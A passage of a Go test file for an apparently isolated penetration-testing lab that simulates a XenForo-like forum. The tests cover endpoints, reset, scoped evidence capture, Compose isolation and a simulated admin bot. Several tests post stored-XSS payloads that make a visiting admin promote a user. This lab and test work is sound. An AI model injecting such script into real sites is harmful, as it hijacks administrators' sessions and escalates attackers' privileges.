	require.Equal(t, http.StatusNotFound, status)
	status, _ = f.rawHTTP(t, http.MethodGet, "/forum/not-a-number", "", "", nil)
	require.Equal(t, http.StatusBadRequest, status)

	status, body = f.rawHTTP(t, http.MethodGet, "/thread/thread-1", "", "", nil)
	require.Equal(t, http.StatusOK, status)
	require.Contains(t, body, "post-1")
	status, _ = f.rawHTTP(t, http.MethodGet, "/thread/thread-missing", "", "", nil)
	require.Equal(t, http.StatusNotFound, status)

	status, _ = f.rawHTTP(t, http.MethodPost, "/post", `{"thread_id":"thread-1","body":"hello"}`, "application/json", nil)
	require.Equal(t, http.StatusUnauthorized, status)
	status, _ = f.rawHTTP(t, http.MethodPost, "/post", `{"thread_id":"thread-missing","body":"hello"}`, "application/json", map[string]string{"X-Session-Token": "xfsess-alice"})
	require.Equal(t, http.StatusNotFound, status)
	status, _ = f.rawHTTP(t, http.MethodPost, "/post", `{"thread_id":"thread-1","body":"   "}`, "application/json", map[string]string{"X-Session-Token": "xfsess-alice"})
	require.Equal(t, http.StatusBadRequest, status)
	oversized := fmt.Sprintf(`{"thread_id":"thread-1","body":%q}`, strings.Repeat("A", 5000))
	status, _ = f.rawHTTP(t, http.MethodPost, "/post", oversized, "application/json", map[string]string{"X-Session-Token": "xfsess-alice"})
	require.Equal(t, http.StatusRequestEntityTooLarge, status)
	status, body = f.rawHTTP(t, http.MethodPost, "/post", `{"thread_id":"thread-1","body":"<b>endpoint post</b>"}`, "application/json", map[string]string{"X-Session-Token": "xfsess-alice"})
	require.True(t, status == http.StatusOK || status == http.StatusCreated)
	var postResp struct {
		PostID string `json:"post_id"`
	}
	require.NoError(t, json.Unmarshal([]byte(body), &postResp))
	require.Equal(t, "post-3", postResp.PostID)
	status, page := f.rawHTTP(t, http.MethodGet, "/thread/thread-1", "", "", nil)
	require.Equal(t, http.StatusOK, status)
	require.Contains(t, page, "<b>endpoint post</b>")

	status, _ = f.rawHTTP(t, http.MethodPost, "/report", `{"post_id":"post-3","reason":"xss"}`, "application/json", nil)
	require.Equal(t, http.StatusUnauthorized, status)
	status, _ = f.rawHTTP(t, http.MethodPost, "/report", `{"post_id":"post-missing","reason":"xss"}`, "application/json", map[string]string{"X-Session-Token": "xfsess-alice"})
	require.Equal(t, http.StatusNotFound, status)
	status, body = f.rawHTTP(t, http.MethodPost, "/report", `{"post_id":"post-3","reason":"stored xss"}`, "application/json", map[string]string{"X-Session-Token": "xfsess-alice"})
	require.Equal(t, http.StatusOK, status)
	require.Contains(t, body, `"post_id":"post-3"`)

	status, _ = f.rawHTTP(t, http.MethodGet, "/admin", "", "", nil)
	require.Equal(t, http.StatusUnauthorized, status)
	status, _ = f.rawHTTP(t, http.MethodGet, "/admin", "", "", map[string]string{"X-Session-Token": "xfsess-alice"})
	require.Equal(t, http.StatusForbidden, status)
	status, body = f.rawHTTP(t, http.MethodGet, "/admin", "", "", map[string]string{"X-Session-Token": "xfsess-admin"})
	require.Equal(t, http.StatusOK, status)
	require.Contains(t, body, "Admin")

	status, _ = f.rawHTTP(t, http.MethodGet, "/admin/user/1", "", "", nil)
	require.Equal(t, http.StatusUnauthorized, status)
	status, _ = f.rawHTTP(t, http.MethodGet, "/admin/user/1", "", "", map[string]string{"X-Session-Token": "xfsess-alice"})
	require.Equal(t, http.StatusForbidden, status)
	status, _ = f.rawHTTP(t, http.MethodGet, "/admin/user/1", "", "", map[string]string{"X-Session-Token": "xfsess-admin"})
	require.Equal(t, http.StatusOK, status)
	status, _ = f.rawHTTP(t, http.MethodGet, "/admin/user/999", "", "", map[string]string{"X-Session-Token": "xfsess-admin"})
	require.Equal(t, http.StatusNotFound, status)

	status, _ = f.rawHTTP(t, http.MethodPost, "/admin/user/2", `{"action":"promote"}`, "application/json", map[string]string{"X-Session-Token": "xfsess-admin"})
	require.Equal(t, http.StatusOK, status)
	role, err := f.UserRole(ctx, "bob")
	require.NoError(t, err)
	require.Equal(t, "admin", role)
	status, _ = f.rawHTTP(t, http.MethodPost, "/admin/user/2", `{"action":"demote"}`, "application/json", map[string]string{"X-Session-Token": "xfsess-admin"})
	require.Equal(t, http.StatusOK, status)
	role, err = f.UserRole(ctx, "bob")
	require.NoError(t, err)
	require.Equal(t, "user", role)
	status, _ = f.rawHTTP(t, http.MethodPost, "/admin/user/2", `{"action":"delete"}`, "application/json", map[string]string{"X-Session-Token": "xfsess-admin"})
	require.Equal(t, http.StatusBadRequest, status)

	status, body = f.rawHTTP(t, http.MethodGet, "/admin/state", "", "", map[string]string{"X-Session-Token": "xfsess-admin"})
	require.Equal(t, http.StatusOK, status)
	require.Contains(t, body, `"users"`)
	status, _ = f.rawHTTP(t, http.MethodGet, "/admin/state", "", "", map[string]string{"X-Session-Token": "xfsess-alice"})
	require.Equal(t, http.StatusForbidden, status)

	status, _ = f.rawHTTP(t, http.MethodPost, "/reset", "", "", nil)
	require.Equal(t, http.StatusOK, status)
	state, err := f.State(ctx)
	require.NoError(t, err)
	require.Len(t, state.Users, 3)
	require.Len(t, state.Posts, 2)
	require.Empty(t, state.Reports)
	require.Empty(t, state.AdminActions)
}

func TestXenForoResetDeterministic(t *testing.T) {
	ctx := context.Background()
	f := newXenForo(t)
	require.NoError(t, f.Seed(ctx))
	initial, err := f.State(ctx)
	require.NoError(t, err)
	require.Equal(t, DefaultXenForoAccounts(), f.SeedAccounts)
	require.Len(t, initial.Users, len(f.SeedAccounts))
	for i, account := range f.SeedAccounts {
		require.Equal(t, account.ID, initial.Users[i].ID)
		require.Equal(t, account.Username, initial.Users[i].Username)
		require.Equal(t, account.Role, initial.Users[i].Role)
	}
	initialJSON, err := json.Marshal(initial)
	require.NoError(t, err)
	require.Len(t, initial.Posts, 2)
	require.Empty(t, initial.Reports)
	require.Empty(t, initial.AdminActions)
	require.Empty(t, initial.XSSExecutions)

	// Mutate fixture state through the post/report/admin-bot flow.
	postID, err := f.PostAsUserInThread(ctx, "alice", "thread-1", `<script>fetch('/admin/user/1')</script>`)
	require.NoError(t, err)
	require.Equal(t, "post-3", postID)
	require.NoError(t, f.ReportPost(ctx, "alice", postID, "xss"))
	require.NoError(t, f.AdminBotVisit(ctx, "thread-1"))
	mutated, err := f.State(ctx)
	require.NoError(t, err)
	require.Len(t, mutated.Posts, 3)
	require.Len(t, mutated.Reports, 1)
	require.NotEmpty(t, mutated.AdminActions)

	// Reset restores the exact deterministic seed state and ID sequence.
	require.NoError(t, f.Reset(ctx))
	resetState, err := f.State(ctx)
	require.NoError(t, err)
	resetJSON, err := json.Marshal(resetState)
	require.NoError(t, err)
	require.Equal(t, string(initialJSON), string(resetJSON))

	postID, err = f.PostAsUserInThread(ctx, "alice", "thread-1", "again")
	require.NoError(t, err)
	require.Equal(t, "post-3", postID, "reset must restore deterministic post id sequence")
	require.NoError(t, Seed(ctx, f.BaseURL))
	resetState, err = f.State(ctx)
	require.NoError(t, err)
	resetJSON, err = json.Marshal(resetState)
	require.NoError(t, err)
	require.Equal(t, string(initialJSON), string(resetJSON))
}

func TestXenForoEvidenceScope(t *testing.T) {
	ctx := context.Background()
	f := newXenForo(t)
	require.NoError(t, f.Seed(ctx))

	token, err := f.Login(ctx, "alice", "alice-lab-pass")
	require.NoError(t, err)
	payload := `<script>fetch('/admin/user/1',{method:'POST',body:'action=promote'})</script>`
	require.NoError(t, f.PostAsUser(ctx, "alice", payload))
	require.NoError(t, f.AdminBotVisit(ctx, "thread-1"))
	state, err := f.State(ctx)
	require.NoError(t, err)
	stateJSON, err := json.Marshal(state)
	require.NoError(t, err)

	// Missing or mismatched bindings and operator secret class fail closed.
	baseCapture := evidence.Capture{
		EngagementID: f.engagementID, RunID: f.runID, NodeID: "node-xf-1",
		ArtifactID: f.artifactID, CaptureSource: "lab-xenforo",
		ScopeRef: f.scopeRef, ApprovalID: f.approvalID,
		Class: domain.SecretClassTargetEvidence, Kind: domain.EvidenceKindSessionToken,
		Encoding: "utf-8", Raw: []byte(token),
	}
	missingApproval := baseCapture
	missingApproval.ApprovalID = ""
	_, err = f.evStore.Capture(ctx, missingApproval)
	require.Equal(t, platform.CodeTargetEvidenceScopeDenied, platform.Code(err))

	missingScope := baseCapture
	missingScope.ScopeRef = ""
	_, err = f.evStore.Capture(ctx, missingScope)
	require.Equal(t, platform.CodeTargetEvidenceScopeDenied, platform.Code(err))

	wrongApproval := baseCapture
	wrongApproval.ApprovalID = "apr-missing"
	_, err = f.evStore.Capture(ctx, wrongApproval)
	require.Equal(t, platform.CodeTargetEvidenceScopeDenied, platform.Code(err))

	wrongArtifact := baseCapture
	wrongArtifact.ArtifactID = "app-missing"
	_, err = f.evStore.Capture(ctx, wrongArtifact)
	require.Equal(t, platform.CodeTargetEvidenceScopeDenied, platform.Code(err))

	operatorClass := baseCapture
	operatorClass.Class = domain.SecretClassOperator
	_, err = f.evStore.Capture(ctx, operatorClass)
	require.Equal(t, platform.CodeOperatorSecretDetected, platform.Code(err))

	// Offline rea_static approval cannot authorize dynamic/lab-xenforo capture.
	reaStaticApproval := baseCapture
	reaStaticApproval.ApprovalID = "apr-xf-rea-static"
	_, err = f.evStore.Capture(ctx, reaStaticApproval)
	require.Error(t, err)
	require.Equal(t, platform.CodeTargetEvidenceScopeDenied, platform.Code(err))

	// Fixture lab approval is the proper mobile_dynamic class bound to the
	// lab-xenforo capture source/lab profile and artifact/scope.
	labApproval, err := f.records.GetApproval(ctx, f.approvalID)
	require.NoError(t, err)
	var proposal map[string]any
	require.NoError(t, json.Unmarshal([]byte(labApproval.ProposedActionJSON), &proposal))
	require.Equal(t, "platform_evidence_capture", proposal["tool"])
	require.Equal(t, "mobile_dynamic", proposal["approval_class"])
	require.Equal(t, "lab-xenforo", proposal["capture_source"])
	require.Equal(t, "lab-xenforo", proposal["lab_profile"])
	require.Equal(t, f.artifactID, proposal["artifact_id"])
	require.Equal(t, f.scopeRef, proposal["scope_ref"])

	// Capture all four proof artifacts: session token, XSS payload, DB rows and
	// admin state, then prove encrypted storage and raw authorized readability.
	evToken := f.captureProof(t, domain.EvidenceKindSessionToken, []byte(token))
	evPayload := f.captureProof(t, domain.EvidenceKindUserData, []byte(payload))
	evRows := f.captureProof(t, domain.EvidenceKindDBDump, stateJSON)
	adminJSON, err := json.Marshal(state.AdminActions)
	require.NoError(t, err)
	evAdmin := f.captureProof(t, domain.EvidenceKindOther, adminJSON)

	proofs := []struct {
		ev  domain.TargetEvidence
		raw []byte
	}{
		{evToken, []byte(token)},
		{evPayload, []byte(payload)},
		{evRows, stateJSON},
		{evAdmin, adminJSON},
	}
	for _, proof := range proofs {
		require.Equal(t, domain.SecretClassTargetEvidence, proof.ev.SecretClass)
		require.True(t, proof.ev.Exempt)
		require.Equal(t, "evidence_raw:read", proof.ev.AccessPolicy)
		require.Equal(t, sha256Ref(proof.raw), proof.ev.PlaintextSHA256)
		require.NotEqual(t, proof.ev.PlaintextSHA256, proof.ev.CiphertextSHA256)
		require.Equal(t, proof.raw, f.openRaw(t, proof.ev.ID))
		f.assertNotInEvidenceStore(t, proof.raw)
	}

	// Report appendix can read raw proof through the scoped exemption.
	appendix := &evidence.AppendixSource{Reader: f.evStore, Exempt: f.exempt, Base: f.base}
	rendered, err := appendix.Build(ctx, f.engagementID, []string{evToken.ID, evPayload.ID, evAdmin.ID})
	require.NoError(t, err)
	require.Contains(t, rendered, token)
	require.Contains(t, rendered, payload)
	require.Contains(t, rendered, "promote")

	// Evidence captured for another engagement fails scope binding.
	require.NoError(t, f.records.CreateEngagement(ctx, domain.Engagement{
		ID: "eng-other", Name: "other", Client: "owner", AuthorizedBy: "owner",
		Status: domain.EngagementDraft, CreatedAt: time.Now().UTC(), UpdatedAt: time.Now().UTC(),
	}))
	otherCapture := baseCapture
	otherCapture.EngagementID = "eng-other"
	_, err = f.evStore.Capture(ctx, otherCapture)
	require.Equal(t, platform.CodeTargetEvidenceScopeDenied, platform.Code(err))
}

func composeStringList(t *testing.T, m map[string]any, key string) []string {
	t.Helper()
	raw, ok := m[key]
	if !ok {
		return nil
	}
	list, ok := raw.([]any)
	require.True(t, ok, "%s must be a list", key)
	out := make([]string, 0, len(list))
	for _, item := range list {
		s, ok := item.(string)
		require.True(t, ok, "%s entries must be strings", key)
		out = append(out, s)
	}
	return out
}

func composeNetworkNames(t *testing.T, m map[string]any, key string) []string {
	t.Helper()
	raw, ok := m[key]
	if !ok {
		return nil
	}
	switch value := raw.(type) {
	case []any:
		out := make([]string, 0, len(value))
		for _, item := range value {
			s, ok := item.(string)
			require.True(t, ok, "%s network entries must be strings", key)
			out = append(out, s)
		}
		return out
	case map[string]any:
		out := make([]string, 0, len(value))
		for name := range value {
			out = append(out, name)
		}
		return out
	default:
		t.Fatalf("%s must be a list or map, got %T", key, raw)
		return nil
	}
}

func containsString(list []string, want string) bool {
	for _, item := range list {
		if item == want {
			return true
		}
	}
	return false
}

func TestXenForoComposeIsolation(t *testing.T) {
	root := repoRoot()
	data, err := os.ReadFile(filepath.Join(root, "compose.yaml"))
	require.NoError(t, err)
	var doc map[string]any
	require.NoError(t, yaml.Unmarshal(data, &doc))
	services, ok := doc["services"].(map[string]any)
	require.True(t, ok, "compose.yaml must define services")

	rawLab, ok := services["lab-xenforo"]
	require.True(t, ok, "compose.yaml must define the opt-in lab-xenforo service")
	lab, ok := rawLab.(map[string]any)
	require.True(t, ok)
	require.Equal(t, []string{"lab-v4-xenforo"}, composeStringList(t, lab, "profiles"))
	require.Equal(t, "pwnix-lab-xenforo:local", lab["image"])
	require.Equal(t, true, lab["read_only"])
	require.NotContains(t, lab, "privileged")
	require.NotContains(t, lab, "volumes")
	require.NotContains(t, lab, "devices")
	require.NotEqual(t, "host", lab["network_mode"])
	require.Contains(t, composeStringList(t, lab, "cap_drop"), "ALL")
	securityOpt := composeStringList(t, lab, "security_opt")
	require.Contains(t, securityOpt, "no-new-privileges:true")

	require.NotContains(t, lab, "ports", "lab-xenforo must not publish host ports")
	require.NotContains(t, lab, "expose", "lab-xenforo must stay internal-only without exposed port wiring")

	build, ok := lab["build"].(map[string]any)
	require.True(t, ok)
	require.Equal(t, ".", build["context"])
	require.Equal(t, "docker/lab-xenforo/Dockerfile", build["dockerfile"])

	networks, ok := doc["networks"].(map[string]any)
	require.True(t, ok)
	labNet, ok := networks["lab-v4-xenforo"].(map[string]any)
	require.True(t, ok, "lab-v4-xenforo network must be defined")
	require.Equal(t, true, labNet["internal"], "lab-v4-xenforo must be internal-only")

	rawAPK, ok := services["lab-xenforo-apk"]
	require.True(t, ok, "compose.yaml must define the opt-in lab-xenforo-apk build service")
	apk, ok := rawAPK.(map[string]any)
	require.True(t, ok)
	require.Equal(t, []string{"lab-v4-xenforo-apk"}, composeStringList(t, apk, "profiles"))
	require.Equal(t, "pwnix-lab-xenforo-apk:local", apk["image"])
	require.NotContains(t, apk, "ports")
	require.NotContains(t, apk, "privileged")
	require.NotContains(t, apk, "volumes")
	require.NotContains(t, apk, "devices")
	require.Equal(t, "none", apk["network_mode"])
	require.Equal(t, true, apk["read_only"])
	apkBuild, ok := apk["build"].(map[string]any)
	require.True(t, ok)
	require.Equal(t, "docker/lab-xenforo-apk/Dockerfile", apkBuild["dockerfile"])
	args, ok := apkBuild["args"].(map[string]any)
	require.True(t, ok)
	require.Equal(t, "${PWNIX_V4_ANDROID_LIVE:-0}", args["PWNIX_ANDROID_LIVE"])

	// Honest isolation: lab-v4-xenforo is the single internal-only network for
	// fixture/gotool traffic. No host ports, loopback bridge or extra network
	// path exists; the gated live test runs from gotool on this network and
	// probes http://lab-xenforo:8080.
	require.Equal(t, []string{"lab-v4-xenforo"}, composeStringList(t, lab, "networks"))
	require.False(t, containsString(composeStringList(t, lab, "networks"), "control"))
	require.False(t, containsString(composeStringList(t, lab, "networks"), "dind-net"))
	_, hasLoopbackNet := networks["lab-v4-xenforo-loopback"]
	require.False(t, hasLoopbackNet, "internal-only lab design must not define an extra loopback bridge/network")

	rawGoTool, ok := services["gotool"]
	require.True(t, ok, "gotool service must exist for the gated live command")
	goTool, ok := rawGoTool.(map[string]any)
	require.True(t, ok)
	require.Contains(t, composeNetworkNames(t, goTool, "networks"), "lab-v4-xenforo", "gotool must join lab-v4-xenforo to reach http://lab-xenforo:8080")

	// Only gotool and the fixture itself may attach the internal lab network;
	// the fixture has no published host ports and no extra bridge/network path.
	labAttached := []string{}
	for name, raw := range services {
		svc, ok := raw.(map[string]any)
		require.True(t, ok, name)
		if svc["privileged"] == true {
			require.Equal(t, "dind", name, "only dind may be privileged")
		}
		if name == "lab-xenforo" || name == "lab-xenforo-apk" {
			require.NotEqual(t, "host", svc["network_mode"], name)
			require.NotContains(t, svc, "volumes", name)
		}
		if containsString(composeNetworkNames(t, svc, "networks"), "lab-v4-xenforo") {
			labAttached = append(labAttached, name)
		}
		require.NotContains(t, composeNetworkNames(t, svc, "networks"), "lab-v4-xenforo-loopback")
	}
	require.ElementsMatch(t, []string{"gotool", "lab-xenforo"}, labAttached, "only gotool and lab-xenforo may attach the internal lab network")
	for name, raw := range services {
		svc, ok := raw.(map[string]any)
		if !ok {
			continue
		}
		portsRaw, ok := svc["ports"].([]any)
		if !ok {
			continue
		}
		for _, rawPort := range portsRaw {
			port, ok := rawPort.(string)
			if !ok {
				continue
			}
			require.False(t, strings.HasPrefix(port, "0.0.0.0:"), "service %s must not publish on 0.0.0.0", name)
			require.NotRegexp(t, `^\d+:\d+$`, port, "service %s must bind published ports to loopback explicitly", name)
			require.NotContains(t, port, "18091", "lab-xenforo must not publish a host port")
		}
	}

	// Compose lab service definitions contain no external hosts other than
	// loopback health checks.
	labDefs, err := yaml.Marshal(map[string]any{"lab-xenforo": lab, "lab-xenforo-apk": apk})
	require.NoError(t, err)
	urlRe := regexp.MustCompile(`https?://([^\s"/]+)`)
	matches := urlRe.FindAllStringSubmatch(string(labDefs), -1)
	for _, m := range matches {
		hostPort := m[1]
		host := strings.Split(hostPort, ":")[0]
		require.Contains(t, []string{"127.0.0.1", "localhost"}, host, "lab compose must not reference external host %q", hostPort)
	}

	// Seed SQL, server source and Dockerfiles are present and pinned/non-root.
	for _, rel := range []string{
		"docker/lab-xenforo/Dockerfile",
		"docker/lab-xenforo/main.go",
		"docker/lab-xenforo/seed.sql",
		"docker/lab-xenforo/README.md",
		"docker/lab-xenforo-apk/Dockerfile",
		"docker/lab-xenforo-apk/AndroidManifest.xml",
		"docker/lab-xenforo-apk/MainActivity.java",
		"docker/lab-xenforo-apk/settings.gradle",
		"docker/lab-xenforo-apk/build.gradle",
		"docker/lab-xenforo-apk/README.md",
		"docker/lab-xenforo-apk/res/xml/network_security_config.xml",
	} {
		info, err := os.Stat(filepath.Join(root, rel))
		require.NoError(t, err, rel)
		require.Greater(t, info.Size(), int64(0), rel)
	}
	for _, rel := range []string{"docker/lab-xenforo/Dockerfile", "docker/lab-xenforo-apk/Dockerfile"} {
		raw, err := os.ReadFile(filepath.Join(root, rel))
		require.NoError(t, err)
		lower := strings.ToLower(string(raw))
		require.NotContains(t, lower, "privileged: true", rel)
		require.NotContains(t, lower, "--privileged", rel)
		require.NotContains(t, lower, "--network host", rel)
		require.NotContains(t, lower, "/var/run/docker.sock", rel)
		require.NotContains(t, lower, ":latest", rel)
		require.Contains(t, string(raw), "USER 65532:65532", rel)
	}
}

func TestXenForoLive(t *testing.T) {
	if os.Getenv("PWNIX_V4_LIVE") != "1" {
		t.Skip("PWNIX_V4_LIVE not set: live lab-xenforo fixture check skipped")
	}
	var candidates []string
	if explicit := strings.TrimSpace(os.Getenv("PWNIX_XENFORO_URL")); explicit != "" {
		if err := validateLabBaseURL(explicit); err != nil {
			t.Skipf("lab-xenforo live fixture URL %q is not a lab-only loopback/internal URL: %v", explicit, err)
		}
		candidates = []string{explicit}
	} else {
		// The fixture is internal-only with no host port published; run the
		// gated live test from gotool attached to lab-v4-xenforo. Host Go skips
		// honestly unless the operator supplies an explicit lab-only URL.
		candidates = []string{"http://lab-xenforo:8080"}
	}
	var f *XenForo
	var failures []string
	for _, baseURL := range candidates {
		candidate := &XenForo{BaseURL: baseURL, AdminURL: baseURL + "/admin", SeedAccounts: DefaultXenForoAccounts()}
		probeCtx, cancel := context.WithTimeout(context.Background(), 3*time.Second)
		_, err := candidate.Healthz(probeCtx)
		cancel()
		if err == nil {
			f = candidate
			break
		}
		failures = append(failures, fmt.Sprintf("%s: %v", baseURL, err))
	}
	if f == nil {
		t.Skipf("lab-xenforo live fixture unreachable (tried %s); no host port is published, run from gotool on internal lab-v4-xenforo network: docker compose --profile dev --profile lab-v4-xenforo run --rm --env PWNIX_V4_LIVE=1 gotool go test ./internal/labfixtures -run TestXenForoLive -count=1 -v",
			strings.Join(failures, "; "))
	}
	ctx, cancel := context.WithTimeout(context.Background(), 15*time.Second)
	defer cancel()
	require.NoError(t, f.Seed(ctx))
	require.NoError(t, f.PostAsUser(ctx, "alice", `<script>fetch('/admin/user/1')</script>`))
	require.NoError(t, f.AdminBotVisit(ctx, "thread-1"))
	require.True(t, f.AdminActionPersisted())
	state, err := f.State(ctx)
	require.NoError(t, err)
	require.NotEmpty(t, state.XSSExecutions)
	require.Equal(t, XenForoExecutionModeSimulation, state.XSSExecutions[0].Mode)
	require.NotRegexp(t, regexp.MustCompile(`(?i)https?://[^\s"']+`), f.PageSource())
	require.NoError(t, f.Reset(ctx))
}

func TestXenForoAdminBotSimulationOnly(t *testing.T) {
	ctx := context.Background()
	f := newXenForo(t)
	require.NoError(t, f.Seed(ctx))

	manifest := XenForoManifest()
	require.Equal(t, XenForoExecutionModeSimulation, manifest.ExecutionMode)
	require.Contains(t, manifest.RealVictimBrowserCapability, "unavailable")
	require.False(t, manifest.ThirdPartyEgress)
	require.Equal(t, "lab-xenforo", manifest.LabProfile)
	require.Equal(t, "mobile_dynamic", manifest.ApprovalClass)

	// Real victim browser/WebView execution fails closed with capability_skip
	// and performs no action; the simulation is never presented as real browser
	// or WebView execution proof.
	err := RealAdminBotVisit(ctx, f.BaseURL, "thread-1")
	require.Error(t, err)
	require.Equal(t, platform.CodeCapabilitySkip, platform.Code(err))
	require.Contains(t, err.Error(), "capability_skip")
	require.Contains(t, err.Error(), "simulation only")
	state, err := f.State(ctx)
	require.NoError(t, err)
	require.Empty(t, state.AdminActions)
	require.Empty(t, state.XSSExecutions)

	require.NoError(t, f.PostAsUser(ctx, "alice", `<script>fetch('/admin/user/1')</script>`))
	require.NoError(t, f.AdminBotVisit(ctx, "thread-1"))
	state, err = f.State(ctx)
	require.NoError(t, err)
	require.Len(t, state.XSSExecutions, 1)
	require.Equal(t, XenForoExecutionModeSimulation, state.XSSExecutions[0].Mode)
	require.Equal(t, "simulated", state.XSSExecutions[0].Result)
	require.Len(t, state.AdminActions, 1)
	require.Equal(t, adminBotSimulationActor, state.AdminActions[0].Actor)

	// Also assert the simulation-only method on the harness.
	require.Equal(t, platform.CodeCapabilitySkip, platform.Code(f.RealAdminBotVisit(ctx, "thread-1")))
}

func assertXenForoStateConsistent(t *testing.T, state *XenForoState) {
	t.Helper()
	posts := make(map[string]string, len(state.Posts))
	for _, post := range state.Posts {
		posts[post.ID] = post.Body
	}
	users := make(map[int]bool, len(state.Users))
	for _, user := range state.Users {
		users[user.ID] = true
	}
	for _, report := range state.Reports {
		require.Contains(t, posts, report.PostID, "report must reference an existing post")
	}
	for _, execution := range state.XSSExecutions {
		body, ok := posts[execution.PostID]
		require.True(t, ok, "xss execution must reference an existing post")
		require.Contains(t, body, strings.TrimSpace(execution.Payload))
		require.Equal(t, XenForoExecutionModeSimulation, execution.Mode)
	}
	for _, action := range state.AdminActions {
		if action.TargetUserID != nil {
			require.True(t, users[*action.TargetUserID], "admin action must reference an existing user")
		}
	}
}

func TestXenForoConcurrentResetBotState(t *testing.T) {
	ctx := context.Background()
	f := newXenForo(t)
	const iterations = 12
	for i := 0; i < iterations; i++ {
		require.NoError(t, f.Seed(ctx))
		require.NoError(t, f.PostAsUser(ctx, "alice", `<script>fetch('/admin/user/1',{method:'POST',body:'action=promote'})</script>`))

		start := make(chan struct{})
		var wg sync.WaitGroup
		errCh := make(chan error, 8)
		var snapshotsMu sync.Mutex
		var snapshots []*XenForoState
		run := func(fn func() error) {
			defer wg.Done()
			<-start
			if err := fn(); err != nil {
				errCh <- err
			}
		}
		wg.Add(4)
		go run(func() error {
			if err := f.Reset(ctx); err != nil {
				return fmt.Errorf("reset: %w", err)
			}
			return nil
		})
		go run(func() error {
			if err := f.AdminBotVisit(ctx, "thread-1"); err != nil {
				return fmt.Errorf("bot visit: %w", err)
			}
			return nil
		})
		for s := 0; s < 2; s++ {
			go run(func() error {
				state, err := f.State(ctx)
				if err != nil {
					return fmt.Errorf("state: %w", err)
				}
				snapshotsMu.Lock()
				snapshots = append(snapshots, state)
				snapshotsMu.Unlock()
				return nil
			})
		}
		close(start)
		wg.Wait()
		close(errCh)
		for err := range errCh {
			require.NoError(t, err)
		}

		// After both reset and bot visit complete, the seeded post with XSS is
		// gone, so no simulated bot action/execution/report may survive.
		state, err := f.State(ctx)
		require.NoError(t, err)
		require.Len(t, state.Posts, 2)
		require.Empty(t, state.Reports)
		require.Empty(t, state.AdminActions)
		require.Empty(t, state.XSSExecutions)

		// Every concurrent state snapshot must be internally consistent; no
		// xss execution/report/admin action may reference a missing post/user.
		for _, snapshot := range snapshots {
			assertXenForoStateConsistent(t, snapshot)
		}
	}
}

func TestXenForoAndroidLive(t *testing.T) {
	if os.Getenv("PWNIX_V4_ANDROID_LIVE") != "1" {
		t.Skip("PWNIX_V4_ANDROID_LIVE not set: Android SDK live APK lane skipped")
	}
	path, ok := WebViewAPKPath()
	if !ok {
		t.Skip("Android SDK lane unavailable: WebView APK not built (build with PWNIX_V4_ANDROID_LIVE=1 docker compose --profile lab-v4-xenforo-apk build lab-xenforo-apk)")
	}
	require.NoError(t, validateAPKFile(path))
}
